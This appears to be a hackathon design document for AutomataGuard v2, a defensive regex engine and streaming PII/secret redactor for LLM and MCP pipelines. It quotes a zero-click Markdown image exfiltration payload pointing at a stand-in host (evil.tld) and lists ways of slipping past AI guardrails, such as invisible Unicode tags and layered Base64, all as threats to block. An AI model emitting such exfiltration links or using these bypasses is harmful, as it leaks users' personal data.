# AutomataGuard v2 — Project Research Document (PRD)

**Event:** KUG Pune Secret Santa Hackathon (Deadline: Jan 1, 2027, 11:59 PM IST)  
**Category:** Open Innovation — Developer Security, Formal Automata & AI Streaming DLP  
**Build-Your-Own-X Core:** Hand-authored TypeScript Regular Expression Compiler (Thompson NFA, Minterm-Compressed Lazy-DFA, Spencer Backtracking VM, IDA/EDA Ambiguity Analyzer, RegexScalpel AST Auto-Repairer, Hopcroft Equivalence Prover, and Pushdown Streaming JSON/MCP Lexer)

---

## 1. Problem Statement

Modern web and AI agent pipelines fail at two tightly coupled regular-language boundaries:

1. **Catastrophic Backtracking (ReDoS) in Single-Threaded Runtimes:** JavaScript (`V8`), Python `re`, and PHP evaluate regexes with Spencer backtracking engines. Untrusted or poorly structured patterns exhibit polynomial ($O(n^k)$) or exponential ($O(2^n)$) backtracking, stalling single-threaded Node.js/edge isolates. Static tools (`recheck`, `CodeQL`) flag vulnerable patterns offline but neither auto-repair them with equivalence proofs nor execute them safely inline.
2. **Broken Streaming PII & Secret Redaction in LLM/MCP Pipelines:**
   - **Split-chunk leakage:** Naive per-chunk regex scanning misses 100% of secrets split across Server-Sent Events (SSE) token boundaries.
   - **Blind holdback TTFT tax:** Existing 2026 JS streaming redactors (`sether`, `guards-md`) fix split chunks by holding a blind 256-character tail buffer, adding 640–2,133 ms to Time-to-First-Token (TTFT) at 30–100 tok/s and stalling short replies completely until stream close.
   - **Parser differentials & exfiltration:** Commercial guardrails are bypassed by invisible Unicode Tags (`U+E0000–U+E007F`), stacked Variation Selectors, multi-layer Base64, split `\uXXXX` JSON escapes, and zero-click Markdown image exfiltration (`![ok](https://evil.tld/?d=[AADHAAR_1])`).
   - **India KYC & Indic script blind spots:** Lightweight browser NER (`Rampart`) drops to ~6% recall on Hindi, while naive zero-width stripping breaks valid Devanagari/Bengali/Malayalam `Virama + ZWNJ/ZWJ` orthography.

---

## 2. Competitor Research & Exploitable Gaps

| Competitor | Approach | Key Strength | Structural Limitation AutomataGuard v2 Solves |
| --- | --- | --- | --- |
| **Sether / GUARDS.md** | TS/Go regex + 256-byte tail holdback | Fast local deterministic guards; MCP boundary framing | Blind 256-char holdback stalls TTFT; native JS `RegExp` unsafe for custom rules; JSON-mode SSE restore breaks on unescaped quotes (`sether`) |
| **openredaction / Piilite** | Local JS regex packs + India KYC (`Piilite`) | Zero-dep India KYC coverage + bare-name propagation | Native backtracking `RegExp`; no ReDoS proof/repair; no Unicode Tag/ContextJ/recursive-decode defense; no signed audit |
| **recheck / RE2 / RE#** | Static ReDoS linter (`recheck`); linear engines (`RE2`, `RE#`) | Proven linear matching (`RE2`, `RE#`); attack synthesis (`recheck`) | `recheck` cannot auto-repair or stream; `RE2` forbids lookarounds & hides DFA prefix states; `RE#` is .NET-only |
| **Betterleaks / TruffleHog** | Go repo scanners (BPE token efficiency / API verification) | High secret recall via BPE token efficiency (`Betterleaks`) | Repo/batch scanners only; not reversible LLM/MCP stream proxies; low-confidence tier flags git SHAs without allowlists |
| **Presidio / Bifrost / Future AGI / Skyflow** | Server sidecars, gateways, commercial vaults | Contextual NER; enterprise policy engines | Exceed Cloudflare Free 10 ms CPU / 128 MB RAM caps; send raw PII across network hops; commercial lock-in |

---

## 3. Product Architecture: Split-Plane, Five-Boundary Design

AutomataGuard v2 enforces redaction across all five agentic boundaries (`input`, `tool_call`, `tool_output`, `stream_output`, `memory_write`) using a **zero-cost Split-Plane architecture**:

- **Edge Plane (Cloudflare Workers Free — <0.4 ms/chunk, <12 MB RAM target):**
  - **Tier 0 (Custom Formal Automata Core):** Hand-written regex parser, Thompson NFA, minterm-compressed Lazy-DFA (8,192-state LRU cap with PikeVM fallback), normalized `(?<=R1)R2(?=R3)` lookarounds, and **DFA-state-guided 0-char idle streaming holdback**.
  - **Adversarial Shadow Canonicalizer:** Fixed-point Unicode Tag/Variation Selector stripping, **RFC 5892 ContextJ** preservation for Indic Virama joiners, UTS #39 confusable skeleton projection (with exact `shadowToOrig` offset mapping), and bounded depth-3 recursive Base64/Hex/percent decoding.
  - **Mathematical Validators & Subword BPE Scorer:** Verhoeff checksum (12-digit Aadhaar / 16-digit VID), Mod-36 GSTIN, Luhn + IIN payment cards, ISO 7064 Mod-97 IBAN, compact 4,096-entry subword BPE token-efficiency scorer, and deterministic git-SHA/UUID/SRI allowlist.
  - **Pushdown Streaming JSON/MCP Lexer:** Handles split `\uXXXX` escapes, re-escapes restored secrets inside JSON strings, and enforces default-deny MCP tool-call token provenance.
  - **Tier 1 Contextual Fusion:** Lightweight Indian/Devanagari honorific + lexicon contextual scorer and session bare-name coreference propagation.
- **Client Plane (Browser SPA + Web Crypto — Raw PII Never Leaves Device Unredacted):**
  - **ReDoS Proof Lab:** Product-NFA IDA/EDA cycle detector, minimal pump-string synthesizer, live Spencer VM vs. Lazy-DFA step race, RegexScalpel AST auto-repair, and Hopcroft DFA symmetric-difference equivalence prover.
  - **Context-Aware AEAD Detokenizer & Exfiltration Firewall:** Ephemeral non-extractable `AES-256-GCM` vault (`AAD`-bound per session/boundary/entity) that hydrates tokens in safe prose while blocking token hydration inside Markdown image/link URLs and HTML attributes.
  - **Tamper-Evident Audit Ledger:** Native Web Crypto `Ed25519` hash-chained receipt log (zero raw PII stored) with 1-click tamper verification and **OASIS SARIF 2.1.0** export.
  - **Thin Kotlin/JVM SDK (`sdk/kotlin/`):** Zero-dependency Ktor-ready wrapper validated against shared JSON conformance vectors.
  - **Timeboxed Optional Tier 2:** Lazy-loaded browser Web Worker (`Rampart` 14.7 MB Q4 ONNX) with a mandatory WebGPU-to-WASM canary self-test (strictly cut-lined if schedule tightens).

---

## 4. Security & Privacy Controls

1. **Zero SSRF Surface:** Cloudflare Worker accepts only hardcoded upstream provider IDs (`mock-sse`, `openai`, `anthropic`, `gemini`, `openrouter`) with `redirect: "manual"`—never arbitrary user URLs.
2. **Fail-Closed Framing:** Malformed JSON-RPC frames, decode-budget exhaustion (>4x expansion or >16 KB), or AST depth >64 abort cleanly with HTTP 422 and zero raw payload reflection.
3. **Strict CSP & Zero-Click Defense:** `default-src 'self'; img-src 'self' data:; connect-src 'self'; script-src 'self' 'wasm-unsafe-eval'`.
4. **No Raw PII in Logs or SARIF:** All audit entries store only keyed `HMAC-SHA-256` blinded fingerprints.

---

## 5. Honest Limitations & Non-Goals

- **No backreferences (`\1`):** Rejected statically because REwBs are NP-complete; prevents silent backtracking fallback.
- **Non-Latin contextual ceiling:** Pure Tier 0 + Tier 1 lexicons/rules mitigate (but do not eliminate) unseen non-Latin free-text names and quasi-identifier inference (e.g., rare diagnosis + PIN code).
- **Complement to IAM:** Inline redaction does not replace provider zero-retention agreements or backend access control.

---

## 6. Success Metrics & 90-Second Demo Acceptance

- **100% catch rate** across 1-byte SSE splits with **0 characters held in idle DFA state**.
- **100% preservation** of Devanagari `क्‌ष` (`Virama + ZWNJ`) and benign git commit SHAs / UUIDs.
- **100% block rate** on zero-click Markdown image exfiltration (`![ok](https://evil.tld/?d=[AADHAAR_1])`).
- **Deterministic Hopcroft proof** on repaired ReDoS regexes and **1-byte tamper detection** on `Ed25519` audit chains.
